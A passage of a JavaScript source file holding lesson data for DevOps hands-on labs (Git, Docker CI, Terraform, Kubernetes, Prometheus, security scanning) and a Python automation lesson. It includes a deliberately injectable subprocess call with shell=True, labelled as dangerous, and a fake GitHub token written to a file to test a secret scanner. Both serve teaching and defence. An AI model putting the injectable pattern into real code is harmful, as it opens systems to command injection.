failing dependency for a while.", "Open after 5 failures, half-open to test", "Protects both sides and speeds recovery."], ["Bulkheads and rate limits", "Isolate resources and cap load.", "Separate pools per dependency, 100 requests per second per client", "One bad client cannot take it all."], ["Graceful degradation", "Reduced service instead of failure.", "Show cached recommendations when the service is down", "Users prefer partial to nothing."], ["Serverless", "Functions run on events, billed per use.", "AWS Lambda behind API Gateway", "Great for spiky or small workloads."], ["Design reviews", "Write a short design doc and review it.", "Goals, options, risks, rollout, rollback", "Catches expensive mistakes early."]]}]
});

/* ---------- DevOps hands-on labs lesson ---------- */
var LABM=[[["Time", "30 minutes"], ["Cost", "free"], ["Needs", "Git, Linux shell"], ["Result", "merged PR"]], [["Time", "45 minutes"], ["Cost", "free"], ["Needs", "Docker, Lab 1 repo"], ["Result", "green pipeline"]], [["Time", "45 minutes"], ["Cost", "about zero"], ["Needs", "AWS account"], ["Result", "VPC created and removed"]], [["Time", "45 minutes"], ["Cost", "free"], ["Needs", "Docker, kind, kubectl"], ["Result", "you can read pod failures"]], [["Time", "45 minutes"], ["Cost", "free"], ["Needs", "Docker Compose"], ["Result", "a working dashboard"]], [["Time", "45 minutes"], ["Cost", "free"], ["Needs", "Trivy, gitleaks"], ["Result", "scanned and documented"]]];
var LABN=[[["GitHub repo", "devops-lab", "cloud", "run"], ["git clone", "local copy", "file", "ok"], ["branch", "feature/healthcheck", "gear", "ok"], ["script", "healthcheck.sh", "file", "ok"], ["pull request", "review", "key", "ok"], ["merge", "main updated", "shield", "ok"]], [["index.html", "the site", "file", "run"], ["Dockerfile", "recipe", "file", "ok"], ["docker build", "image", "gear", "ok"], ["docker run", "container", "server", "ok"], ["git push", "trigger", "cloud", "ok"], ["Actions", "builds image", "shield", "ok"]], [["AWS login", "SSO or key", "key", "run"], ["main.tf", "the code", "file", "ok"], ["init", "provider", "gear", "ok"], ["plan", "preview", "clock", "ok"], ["apply", "create", "cloud", "ok"], ["destroy", "clean up", "shield", "ok"]], [["kind cluster", "local", "server", "run"], ["Deployment", "3 replicas", "gear", "ok"], ["Service", "stable address", "cloud", "ok"], ["self-heal", "pod deleted", "shield", "ok"], ["bad image", "ImagePullBackOff", "key", "bad"], ["rollout undo", "fixed", "clock", "ok"]], [["node-exporter", "host metrics", "server", "run"], ["Prometheus", "scrapes", "gear", "ok"], ["PromQL", "query", "file", "ok"], ["Grafana", "dashboard", "cloud", "ok"], ["alert idea", "CPU above 80%", "key", "ok"], ["compose down", "clean up", "shield", "ok"]], [["trivy image", "CVEs", "shield", "run"], ["trivy config", "misconfig", "gear", "ok"], ["gitleaks", "secrets", "key", "ok"], ["safer image", "non-root", "server", "ok"], ["CI scan", "pipeline step", "cloud", "ok"], ["design note", "README", "file", "ok"]]];
var LABC=["Branch, commit, push, merge", "Build locally, then in CI", "Code, plan, apply, destroy", "Deploy, break, diagnose, roll back", "Measure, query, visualise", "Scan, fix, document"];
function LABMetrics(s){return LABM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawLAB(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=LABN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,LABC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'labs',icon:'gear',parts:[["server", {}, "Lab", "A small project that proves a skill."], ["cloud", {}, "Pipeline", "Automation that builds and checks your work."], ["file", {"t": "doc"}, "Notes", "What you write down as you learn."], ["shield", {}, "Cleanup", "Destroy lab resources so nothing costs money."]],name:'DevOps hands-on labs',
  blurb:"Six step-by-step labs, one for each roadmap stage: Git, Docker with CI, Terraform, Kubernetes, Prometheus and Grafana, and security scans.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawLAB,metrics:LABMetrics,
  steps:[{"label": "Lab 1", "tag": "STAGE 1", "title": "Lab 1: Git workflow and a Bash health-check script", "text": "Goal: make a repository, work on a branch, write a small script and merge it through a pull request. You need a GitHub account and a Linux terminal (a VM over SSH is fine). Everything here is free and takes about 30 minutes.", "idea": "Never commit to main directly: branch, push, review, merge.", "scene": {"k": 0}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. Create the repository", "In the GitHub website click New repository. Name it devops-lab and tick Add a README.", "devops-lab", "GUI in your browser. Check: you see README.md on the repo page."], ["2. Make an SSH key", "SSH keys let Git log in without a password. -t ed25519 is the key type, -C is a label. Press Enter to accept the default path and set a passphrase when asked (the prompt is masked).", "ssh-keygen -t ed25519 -C \"devops-lab\"\ncat ~/.ssh/id_ed25519.pub", "Terminal. Copy the PUBLIC key (.pub) into GitHub, Settings, SSH keys. Never share the file without .pub. Check: ssh -T git@github.com says Hi and your name."], ["3. Clone", "Download the repo. Use the SSH address from the green Code button.", "git clone git@github.com:YOUR-USER/devops-lab.git\ncd devops-lab", "Terminal. Check: ls shows README.md."], ["4. Create a branch", "switch -c means create and move to a new branch.", "git switch -c feature/healthcheck", "Terminal. Check: git branch shows * feature/healthcheck."], ["5. Write the script", "set -euo pipefail stops on errors (-e), unset variables (-u) and broken pipes. Open nano, paste, save with Ctrl+O, Enter, Ctrl+X.", "nano healthcheck.sh\n\n#!/usr/bin/env bash\nset -euo pipefail\necho \"Host: $(hostname)\"\necho \"Uptime: $(uptime -p)\"\ndf -h / | tail -1\nfree -h | sed -n 2p", "Terminal. Type the lines after the blank line inside nano, not in the shell."], ["6. Make it executable and run", "chmod +x adds the execute permission.", "chmod +x healthcheck.sh\n./healthcheck.sh", "Terminal. Check: it prints host, uptime, disk and memory."], ["7. Commit and push", "add stages the file. commit -m saves with a message. push -u sends the branch and remembers it.", "git add healthcheck.sh\ngit commit -m \"Add health check script\"\ngit push -u origin feature/healthcheck", "Terminal. Check: GitHub shows a banner offering to open a pull request."], ["8. Pull request and merge", "Open the pull request, read the diff, then Merge. Delete the branch. Pull main locally.", "git switch main\ngit pull", "GUI for the PR, terminal for the pull. Check: ls shows healthcheck.sh on main."], ["Write it down", "Add a short Lab 1 section to your README: what you built and what each command did. This is portfolio material.", "No command here. Follow the text.", "Notes file or README."]]}, {"label": "Lab 2", "tag": "STAGE 2", "title": "Lab 2: Containerise a site and build it in CI", "text": "Goal: package a tiny web page in a Docker image, run it, then let GitHub Actions build it on every push. Needs Docker on your VM or laptop and the repo from Lab 1. Short files are created with printf, the pipeline file with nano.", "idea": "If it builds on your machine but not in CI, the pipeline found a hidden assumption.", "scene": {"k": 1}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. New branch and page", "Work on a branch again.", "git switch -c feature/container\necho \"<h1>Hello from my DevOps lab</h1>\" > index.html", "Terminal."], ["2. Write the Dockerfile", "FROM picks the base image, COPY puts the page inside. printf prints the text and turns each backslash n into a new line.", "printf \"FROM nginx:1.27-alpine\\nCOPY index.html /usr/share/nginx/html/index.html\\n\" > Dockerfile\ncat Dockerfile", "Terminal. Check: cat shows two lines."], ["3. Build the image", "-t names and tags the image. The dot is the build context, the current folder.", "docker build -t labsite:1.0.0 .", "Terminal. Check: docker images lists labsite 1.0.0."], ["4. Run it", "-d runs in the background, --name names it, -p 8080:80 maps your port 8080 to the container port 80.", "docker run -d --name labsite -p 8080:80 labsite:1.0.0\ncurl http://localhost:8080", "Terminal. Check: curl prints your heading. On a VM from your laptop use an SSH tunnel: ssh -L 8080:localhost:8080 user@vm."], ["5. Look inside", "Read logs and the running list.", "docker logs labsite\ndocker ps", "Terminal. Check: logs show your curl request."], ["6. Create the pipeline", "This workflow builds the image on every push and pull request. permissions keeps the token read-only. Create the folder, then open nano and paste.", "mkdir -p .github/workflows\nnano .github/workflows/ci.yml\n\nname: ci\non:\n  push:\n    branches: [main]\n  pull_request:\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v6\n      - run: docker build -t labsite:${{ github.sha }} .", "Terminal. YAML is strict about spaces, use two spaces and no tabs. For long files you can write it in Notepad and copy it over with scp."], ["7. Push and watch", "Commit everything and push the branch, open a pull request and watch the checks.", "git add .\ngit commit -m \"Add site, Dockerfile and CI\"\ngit push -u origin feature/container", "GUI: the Actions tab shows the run. Check: a green tick. If it is red, open the log and read the first error."], ["8. Clean up", "Remove the container.", "docker rm -f labsite", "Terminal."]]}, {"label": "Lab 3", "tag": "STAGE 3", "title": "Lab 3: A VPC with Terraform, then destroy it", "text": "Goal: create a network (VPC and one subnet) on AWS with code, look at it, then delete it. A VPC and subnet are free, but set a billing budget first and always destroy at the end. Needs Terraform and the AWS CLI.", "idea": "Plan before apply, destroy before you sleep.", "scene": {"k": 2}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. Safety first", "In the AWS console turn on MFA for your sign-in and create a budget alert of a few dollars.", "No command here. Follow the text.", "GUI in the AWS console, Billing, Budgets."], ["2. Sign in from the CLI", "Prefer SSO: it opens the browser and stores short-lived credentials. If you must use an access key, make it for a least-privilege user, never put it in a file in Git, and delete the key when the lab ends.", "aws configure sso\naws sts get-caller-identity", "Terminal. Check: sts get-caller-identity prints your account and role."], ["3. Project folder and ignore file", "The state file can contain secrets, so keep it out of Git.", "mkdir tf-lab\ncd tf-lab\nprintf \".terraform/\\n*.tfstate*\\ntfplan\\n\" > .gitignore", "Terminal."], ["4. Write main.tf", "Provider block says which cloud and region. Two resource blocks make the VPC and a subnet inside it.", "nano main.tf\n\nterraform {\n  required_providers {\n    aws = {\n      source  = \"hashicorp/aws\"\n      version = \"~> 6.0\"\n    }\n  }\n}\n\nprovider \"aws\" {\n  region = \"ap-south-1\"\n}\n\nresource \"aws_vpc\" \"lab\" {\n  cidr_block = \"10.0.0.0/16\"\n  tags = {\n    Name = \"opslens-lab\"\n  }\n}\n\nresource \"aws_subnet\" \"public\" {\n  vpc_id     = aws_vpc.lab.id\n  cidr_block = \"10.0.1.0/24\"\n  tags = {\n    Name = \"opslens-lab-public\"\n  }\n}", "Terminal. If you used a profile name with SSO, run export AWS_PROFILE=your-profile first. For a long file, write it in Notepad and scp it."], ["5. Init, format, validate", "init downloads the provider. fmt tidies the style. validate checks the syntax.", "terraform init\nterraform fmt\nterraform validate", "Terminal. Check: Success! The configuration is valid."], ["6. Plan", "-out saves the plan so apply does exactly this and nothing else.", "terraform plan -out tfplan", "Terminal. Check: Plan: 2 to add, 0 to change, 0 to destroy."], ["7. Apply and verify", "Apply the saved plan, then ask AWS to confirm.", "terraform apply tfplan\naws ec2 describe-vpcs --filters Name=tag:Name,Values=opslens-lab --query \"Vpcs[].VpcId\" --output text --region ap-south-1", "Terminal, or GUI: VPC console in ap-south-1 shows opslens-lab."], ["8. Destroy", "Type yes when asked. Then delete any access key you created for this lab.", "terraform destroy", "Terminal. Check: Destroy complete! Resources: 2 destroyed."]]}, {"label": "Lab 4", "tag": "STAGE 4", "title": "Lab 4: A Kubernetes cluster, a bad release and a rollback", "text": "Goal: run a real cluster on your own machine with kind (Kubernetes in Docker), deploy three copies of an app, break it on purpose and fix it with a rollback. Needs Docker, kind and kubectl. Free.", "idea": "Break it on purpose in a lab so the first real failure is not a surprise.", "scene": {"k": 3}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. Check tools", "Make sure all three work.", "docker ps\nkind version\nkubectl version --client", "Terminal."], ["2. Create the cluster", "--name lets you run several clusters. It takes about a minute.", "kind create cluster --name lab\nkubectl cluster-info --context kind-lab", "Terminal. Check: it prints the control plane address."], ["3. Deploy three copies", "A Deployment keeps the wanted number of pods running.", "kubectl create deployment web --image=nginx:1.27 --replicas=3\nkubectl get pods", "Terminal. Check: three pods, status Running."], ["4. Expose it", "expose creates a Service. port-forward lets your laptop reach it. Run the forward in a second terminal.", "kubectl expose deployment web --port=80\nkubectl port-forward svc/web 8080:80\ncurl http://localhost:8080", "Terminal. Check: curl shows the nginx welcome page."], ["5. Watch it self-heal", "Delete one pod and watch Kubernetes create another. -w watches changes, press Ctrl+C to stop.", "kubectl get pods -w\nkubectl delete pod POD-NAME", "Use two terminals: watch in one, delete in the other. Copy POD-NAME from get pods."], ["6. Ship a bad release", "Point the container at an image tag that does not exist.", "kubectl set image deployment/web nginx=nginx:does-not-exist\nkubectl get pods", "Terminal. Check: new pods show ErrImagePull then ImagePullBackOff while the old pods keep serving."], ["7. Diagnose", "describe lists events. Read the last lines: Failed to pull image.", "kubectl describe pod POD-NAME\nkubectl rollout status deployment/web", "Terminal. Use a pod that is not Running."], ["8. Roll back", "undo returns to the last working revision.", "kubectl rollout undo deployment/web\nkubectl rollout status deployment/web\nkubectl get pods", "Terminal. Check: all pods Running with the nginx:1.27 image."], ["9. Clean up", "Delete the whole cluster.", "kind delete cluster --name lab", "Terminal."]]}, {"label": "Lab 5", "tag": "STAGE 5", "title": "Lab 5: Metrics and a dashboard with Prometheus and Grafana", "text": "Goal: collect metrics from a machine and look at them in a dashboard. Three containers run with Docker Compose. Ports are bound to 127.0.0.1 so only your own machine can open them. Newer image tags may exist; keep the pinned ones for this lab.", "idea": "You cannot alert on what you never measured.", "scene": {"k": 4}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. Folder", "One folder for the lab.", "mkdir obs-lab\ncd obs-lab", "Terminal."], ["2. Prometheus config", "Tells Prometheus what to scrape every 15 seconds.", "nano prometheus.yml\n\nglobal:\n  scrape_interval: 15s\nscrape_configs:\n  - job_name: prometheus\n    static_configs:\n      - targets: [\"localhost:9090\"]\n  - job_name: node\n    static_configs:\n      - targets: [\"node-exporter:9100\"]", "Terminal."], ["3. Compose file", "Three services. The config file is mounted read-only (:ro).", "nano compose.yaml\n\nservices:\n  prometheus:\n    image: prom/prometheus:v3.5.0\n    volumes:\n      - ./prometheus.yml:/etc/prometheus/prometheus.yml:ro\n    ports:\n      - \"127.0.0.1:9090:9090\"\n  node-exporter:\n    image: prom/node-exporter:v1.9.1\n  grafana:\n    image: grafana/grafana:12.1.0\n    ports:\n      - \"127.0.0.1:3000:3000\"", "Terminal. Two spaces per level, no tabs."], ["4. Start", "-d runs in the background.", "docker compose up -d\ndocker compose ps", "Terminal. Check: three services Up. On a VM, open a tunnel from your laptop: ssh -L 3000:localhost:3000 -L 9090:localhost:9090 user@vm."], ["5. Check targets", "Open the Targets page. Both jobs must be UP.", "http://localhost:9090/targets", "GUI in your browser."], ["6. First queries", "up shows what is scraped. The second one is CPU busy percent across the machine.", "up\n100 - (avg(rate(node_cpu_seconds_total{mode=\"idle\"}[5m])) * 100)", "GUI: Graph tab in Prometheus. Check: a line appears."], ["7. Grafana", "Open the page, sign in with admin and admin, then choose a new password when asked. Add a data source, type Prometheus, URL http://prometheus:9090, Save and test. Create a dashboard and add the CPU query as a panel.", "http://localhost:3000", "GUI. Check: the panel draws a graph."], ["8. Design an alert", "Write one alert on paper: what, threshold, duration, who is told, what to do first. Example: CPU above 80 percent for 10 minutes, page the on-call, runbook says check top processes.", "No command here. Follow the text.", "Notes file."], ["9. Clean up", "Stops and removes the containers.", "docker compose down", "Terminal."]]}, {"label": "Lab 6", "tag": "STAGE 6", "title": "Lab 6: Security scans, a safer image and a design note", "text": "Goal: scan the Lab 2 project for vulnerabilities, misconfigurations and secrets, fix what you find, and document the result. Use the labsite repo. Needs Trivy and gitleaks installed.", "idea": "Scan early, fix what matters, and write down why.", "scene": {"k": 5}, "cols": ["What and why", "Command or file contents", "Where to run it and how to check"], "rows": [["1. Scan the image", "Looks for known vulnerabilities. --severity limits the report to the serious ones.", "trivy image --severity HIGH,CRITICAL labsite:1.0.0", "Terminal. Read the table: package, installed version, fixed version."], ["2. Scan the config", "Checks the Dockerfile and other config for risky settings such as running as root.", "trivy config .", "Terminal. Note each finding and why it matters."], ["3. Try the secret scanner", "Create a clearly fake token, scan, then delete it. Never commit it, even a fake one.", "echo \"token = ghp_a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8\" > leak.txt\ngitleaks dir .\nrm leak.txt", "Terminal. Check: gitleaks reports a finding in leak.txt. The scanner must see it before an attacker does."], ["4. Use a non-root image", "This variant of nginx runs as a normal user and listens on 8080, so the port map changes.", "printf \"FROM nginxinc/nginx-unprivileged:1.27-alpine\\nCOPY index.html /usr/share/nginx/html/index.html\\n\" > Dockerfile\ndocker build -t labsite:1.0.1 .\ndocker run -d --name labsite -p 8080:8080 labsite:1.0.1", "Terminal. Check: curl http://localhost:8080 still works."], ["5. Scan again", "Compare with step 2.", "trivy config .\ntrivy image --severity HIGH,CRITICAL labsite:1.0.1", "Terminal. Fewer config findings is the goal."], ["6. Add a scan to CI", "Add a Trivy step to your workflow with the official aquasecurity/trivy-action. Check its README for the current version and pin it to a commit SHA, as the DevSecOps lesson explains.", "No command here. Follow the text.", "Terminal or GitHub editor. Check: the Actions run shows the scan step."], ["7. Write the design note", "In README add: what it does, diagram in words, how to deploy, how to roll back, what it costs, what you secured and what you would improve next.", "No command here. Follow the text.", "README.md. This is what a hiring manager reads."], ["8. Clean up", "Remove the container.", "docker rm -f labsite", "Terminal."]]}]
});

/* ---------- Python for automation lesson ---------- */
var PYTM=[[["Level", "Beginner"], ["Tool", "venv, pip"], ["File", "requirements.txt"], ["Time", "20 minutes"]], [["Level", "Beginner"], ["Modules", "pathlib, re, collections"], ["Input", "auth.log"], ["Output", "top offenders"]], [["Level", "Intermediate"], ["Library", "requests"], ["Secret", "environment variable"], ["Rule", "always a timeout"]], [["Level", "Intermediate"], ["Library", "boto3"], ["Credentials", "profile or SSO"], ["Safety", "DryRun"]], [["Level", "Intermediate"], ["Safe call", "list, not a string"], ["Log", "logging module"], ["Exit code", "0 ok, non-zero fail"]], [["Level", "Intermediate"], ["Test", "pytest -q"], ["Lint", "ruff check ."], ["Schedule", "cron or Actions"]]];
var PYTN=[[["python3", "interpreter", "gear", "run"], ["venv", ".venv folder", "file", "ok"], ["activate", "prompt changes", "key", "ok"], ["pip install", "packages", "cloud", "ok"], ["requirements.txt", "pinned list", "file", "ok"], [".gitignore", "skip .venv", "shield", "ok"]], [["Path.read_text", "load file", "file", "run"], ["filter lines", "Failed password", "gear", "ok"], ["re.findall", "pull IPs", "key", "ok"], ["Counter", "count", "clock", "ok"], ["argparse", "--file", "server", "ok"], ["report", "top 5", "shield", "ok"]], [["requests.get", "call", "cloud", "run"], ["timeout=5", "never hang", "clock", "ok"], ["raise_for_status", "catch errors", "shield", "ok"], [".json()", "parse", "file", "ok"], ["env token", "not in code", "key", "ok"], ["retries", "backoff", "gear", "ok"]], [["boto3 client", "ec2", "cloud", "run"], ["paginate", "all results", "gear", "ok"], ["filter", "missing tag", "key", "ok"], ["report", "list owners", "file", "ok"], ["DryRun", "safe test", "shield", "ok"], ["least privilege", "read-only role", "server", "ok"]], [["subprocess.run", "call a tool", "gear", "run"], ["list args", "no shell", "shield", "ok"], ["logging", "levels", "file", "ok"], ["try/except", "known errors", "key", "ok"], ["sys.exit(1)", "signal failure", "clock", "ok"], ["main()", "entry point", "server", "ok"]], [["pytest", "tests", "shield", "run"], ["ruff", "lint", "gear", "ok"], ["README", "how to use", "file", "ok"], ["cron", "schedule", "clock", "ok"], ["Actions", "CI run", "cloud", "ok"], ["container", "package", "server", "ok"]]];
var PYTC=["Isolate, install, freeze", "From a log to a ranked list", "A careful API call", "Audit before you act", "Safe, logged, predictable", "From script to tool"];
function PYTMetrics(s){return PYTM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawPYT(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=PYTN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,PYTC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'python',icon:'gear',parts:[["server", {}, "Script", "A small program that does one job."], ["cloud", {}, "Library", "Reusable code from PyPI."], ["file", {"t": "doc"}, "Venv", "A private set of packages per project."], ["shield", {}, "Secret", "A token that must stay out of code."]],name:'Python for automation',
  blurb:"Virtual environments, parsing logs, web APIs, boto3, safe subprocess use, tests, linting and scheduling.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawPYT,metrics:PYTMetrics,
  steps:[{"label": "Setup", "tag": "START", "title": "Python setup: virtual environments and packages", "text": "Python is the glue language of DevOps and security: it reads logs, calls APIs and drives cloud tools. Start every project in its own virtual environment so packages for one script never break another.", "idea": "One project, one virtual environment, one requirements file.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Check version", "See which Python you have.", "python3 --version", "Most Linux servers ship Python 3."], ["Create a venv", "-m venv runs the venv module and makes a private folder.", "python3 -m venv .venv", "Stops packages clashing between projects."], ["Activate it", "Your prompt shows (.venv) when active.", "source .venv/bin/activate", "Now python and pip use the private copy."], ["Install a package", "pip downloads from PyPI.", "pip install requests", "On Debian and Ubuntu a system-wide pip install can fail with externally-managed-environment. Use a venv."], ["Freeze versions", "Write exact versions to a file and rebuild later.", "pip freeze > requirements.txt\npip install -r requirements.txt", "Repeatable installs on another machine or in CI."], ["Ignore the venv", "Do not commit it.", ".venv/", "Add it to .gitignore. Commit requirements.txt only."], ["Leave the venv", "Return to the normal shell.", "deactivate", "Safe to run any time."]]}, {"label": "Files and logs", "tag": "CORE", "title": "Read files, parse logs and take arguments", "text": "Most automation is: read something, pick out the interesting lines, count or reshape them, and print a result. Python makes this short. Here you count failed SSH logins per address, a useful job for both DevOps and SOC work.", "idea": "Read, filter, count, report.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Read a file", "pathlib is the modern way to handle paths.", "from pathlib import Path\ntext = Path(\"auth.log\").read_text()", "Simple and works on every OS."], ["Filter lines", "A list comprehension keeps matching lines.", "failed = [l for l in text.splitlines() if \"Failed password\" in l]", "Short and readable."], ["Pull out addresses", "A regular expression captures the IPv4 address.", "import re\nips = [m.group(1) for l in failed if (m := re.search(r\"from (\\d+\\.\\d+\\.\\d+\\.\\d+)\", l))]", "Walrus := assigns and tests in one step."], ["Count", "Counter tallies items.", "from collections import Counter\nfor ip, n in Counter(ips).most_common(5):\n    print(ip, n)", "The top attackers rise to the top."], ["JSON", "Convert text to Python data and back.", "import json\ndata = json.loads(raw)\nprint(json.dumps(data, indent=2))", "APIs and cloud tools speak JSON."], ["Command-line arguments", "argparse builds --help for free.", "import argparse\np = argparse.ArgumentParser()\np.add_argument(\"--file\", required=True)\nargs = p.parse_args()", "Scripts become reusable tools."], ["Run it", "Pass the log file.", "python3 failed_logins.py --file auth.log", "Try python3 failed_logins.py --help."]]}, {"label": "APIs", "tag": "HTTP", "title": "Call web APIs safely with requests", "text": "Almost every tool has an API: GitHub, cloud providers, ticketing, monitoring. The requests library sends the call. Safe habits matter: always set a timeout, check the status, and keep tokens out of your code.", "idea": "Timeout, status check, token from the environment.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Simple call", "Without a timeout a script can hang forever.", "import requests\nr = requests.get(\"https://api.github.com/zen\", timeout=5)", "Always pass timeout."], ["Check the result", "Raises an error for 4xx and 5xx.", "r.raise_for_status()\nprint(r.text)", "Fail loudly instead of using bad data."], ["Parse JSON", "Turn the body into Python data.", "data = r.json()", "Then index like a dictionary."], ["Token from environment", "Read secrets from the environment, never from the source file.", "import os\ntoken = os.environ[\"API_TOKEN\"]\nheaders = {\"Authorization\": f\"Bearer {token}\"}", "Code in Git must contain no secrets."], ["Set the token safely", "read -s hides what you type and keeps it out of shell history.", "read -s API_TOKEN\nexport API_TOKEN", "Revoke the token when you are done."], ["Retries with backoff", "Retry temporary failures with growing waits.", "from requests.adapters import HTTPAdapter\nfrom urllib3.util.retry import Retry\ns = requests.Session()\ns.mount(\"https://\", HTTPAdapter(max_retries=Retry(total=3, backoff_factor=1, status_forcelist=[502, 503, 504])))", "Handles blips without hammering the server."], ["Pagination", "APIs return pages. Loop until there is no next page.", "while url:\n    r = s.get(url, timeout=5)\n    items += r.json()\n    url = r.links.get(\"next\", {}).get(\"url\")", "Many APIs use the Link header."]]}, {"label": "Cloud with boto3", "tag": "AWS", "title": "Automate AWS with boto3", "text": "boto3 is the AWS SDK for Python. A common first job is an audit: find resources missing a required tag. Credentials come from your configured profile or SSO session, never from the script. Start read-only, and use a dry run before any change.", "idea": "Read first, change second, dry run in between.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Install", "Inside your venv.", "pip install boto3", "Also install the AWS CLI separately to sign in."], ["Create a client", "Credentials are found automatically from your profile.", "import boto3\nec2 = boto3.client(\"ec2\", region_name=\"ap-south-1\")", "Never write keys in the script."], ["List with a paginator", "Results come in pages. A paginator handles that.", "pages = ec2.get_paginator(\"describe_instances\").paginate()\ninstances = [i for p in pages for r in p[\"Reservations\"] for i in r[\"Instances\"]]", "Plain calls can miss items."], ["Find untagged instances", "Keep those without an Owner tag.", "missing = [i[\"InstanceId\"] for i in instances if \"Owner\" not in {t[\"Key\"] for t in i.get(\"Tags\", [])}]", "Cost and security audits start here."], ["Dry run a change", "With DryRun the call only checks permission.", "try:\n    ec2.stop_instances(InstanceIds=missing, DryRun=True)\nexcept ec2.exceptions.ClientError as e:\n    print(e.response[\"Error\"][\"Code\"])", "DryRunOperation means it would have worked."], ["Least privilege", "Run the script with a role that can only describe, not change.", "ec2:DescribeInstances only", "A bug cannot delete anything."]]}, {"label": "Robust scripts", "tag": "QUALITY", "title": "Run commands, log properly and exit cleanly", "text": "Scripts that run unattended must behave. Call other programs safely, log what happened, handle expected errors, and return an exit code so cron or a pipeline knows whether it worked.", "idea": "A good script tells you what it did and fails with a clear code.", "scene": {"k": 4}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Run a command", "A list of arguments avoids shell injection. check=True raises an error if it fails.", "import subprocess\nout = subprocess.run([\"df\", \"-h\", \"/\"], capture_output=True, text=True, check=True).stdout", "Avoid shell=True with any input you did not write."], ["Why not shell=True", "A string passed to the shell lets special characters run extra commands.", "subprocess.run(f\"ping {host}\", shell=True)", "Dangerous if host comes from a user or a file."], ["Log, do not print", "Levels and timestamps help debugging.", "import logging\nlogging.basicConfig(level=logging.INFO, format=\"%(asctime)s %(levelname)s %(message)s\")\nlogging.info(\"started\")", "Easy to send to a file or a log system."], ["Catch specific errors", "Name the error you expect.", "try:\n    data = json.loads(raw)\nexcept json.JSONDecodeError as e:\n    logging.error(\"bad JSON: %s\", e)\n    sys.exit(1)", "A bare except hides real bugs."], ["Exit codes", "Zero means success. Anything else means failure.", "import sys\nsys.exit(0 if ok else 1)", "Pipelines and cron act on it."], ["Entry point", "Lets you import the file in tests without running it.", "def main():\n    ...\n\nif __name__ == \"__main__\":\n    main()", "Standard layout for every script."]]}, {"label": "Ship it", "tag": "RELEASE", "title": "Test, lint, schedule and publish your script", "text": "A script becomes a tool when it has tests, a linter, a README and a schedule. pytest runs your checks, ruff finds style problems and bugs fast, and cron or GitHub Actions runs it on time.", "idea": "Tested, linted, documented, scheduled.", "scene": {"k": 5}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Write a test", "A function starting with test_ is found by pytest.", "def test_count():\n    assert count_failed([\"Failed password from 1.2.3.4\"]) == 1", "Tests protect you when you change code."], ["Run tests", "-q gives a short report.", "pytest -q", "Add pip install pytest to your venv first."], ["Lint and format", "ruff checks and formats very quickly.", "pip install ruff\nruff check .\nruff format .", "Catches mistakes before review."], ["Schedule with cron", "Minute, hour, day, month, weekday. This runs daily at 03:00 and logs output. Use the venv python by full path.", "0 3 * * * /home/ops/.venv/bin/python /home/ops/report.py >> /home/ops/report.log 2>&1", "Edit with crontab -e."], ["Run tests in CI", "Every push runs the tests.", "- uses: actions/checkout@v6\n- uses: actions/setup-python@v6\n  with:\n    python-version: \"3.13\"\n- run: pip install -r requirements.txt pytest\n- run: pytest -q", "Same checks for everyone."], ["Document it", "Say what it does, how to install and how to run it.", "README.md: purpose, install, usage, example output", "The README is part of the tool."]]}]
});

var SECT=[
 {id:'devops',kind:'lesson',lesson:'devops',tag:'FOUNDATIONS',icon:'gear'},
 {id:'git',kind:'lesson',lesson:'git',tag:'Code',icon:'branch'},
 {id:'python',kind:'lesson',lesson:'python',tag:'AUTOMATION',icon:'gear'},
 {id:'docker',kind:'lesson',lesson:'docker',tag:'Containers',icon:'container'},
 {id:'compose',kind:'lesson',lesson:'compose',tag:'CONTAINERS',icon:'server'},
 {id:'kubernetes',kind:'lesson',lesson:'kubernetes',tag:'Containers',icon:'pod'},
 {id:'k8sprod',kind:'lesson',lesson:'k8sprod',tag:'KUBERNETES',icon:'shield'},
 {id:'cloud',kind:'lesson',lesson:'cloud',tag:'CLOUD',icon:'cloud'},
 {id:'aws',kind:'aws',name:'AWS',tag:'Cloud',icon:'cloud'},
 {id:'network',kind:'lesson',lesson:'network',tag:'Foundations',icon:'cloud'},
 {id:'scaling',kind:'lesson',lesson:'scaling',tag:'Architecture',icon:'lb'},
 {id:'arch',kind:'lesson',lesson:'arch',tag:'ARCHITECTURE',icon:'cloud'},
 {id:'pipeline',kind:'lesson',lesson:'pipeline',tag:'Delivery',icon:'rocket'},
 {id:'actions',kind:'lesson',lesson:'actions',tag:'CI/CD',icon:'gear'},
 {id:'deploy',kind:'lesson',lesson:'deploy',tag:'RELEASE',icon:'cloud'},
 {id:'terraform',kind:'lesson',lesson:'terraform',tag:'Infrastructure',icon:'gear'},
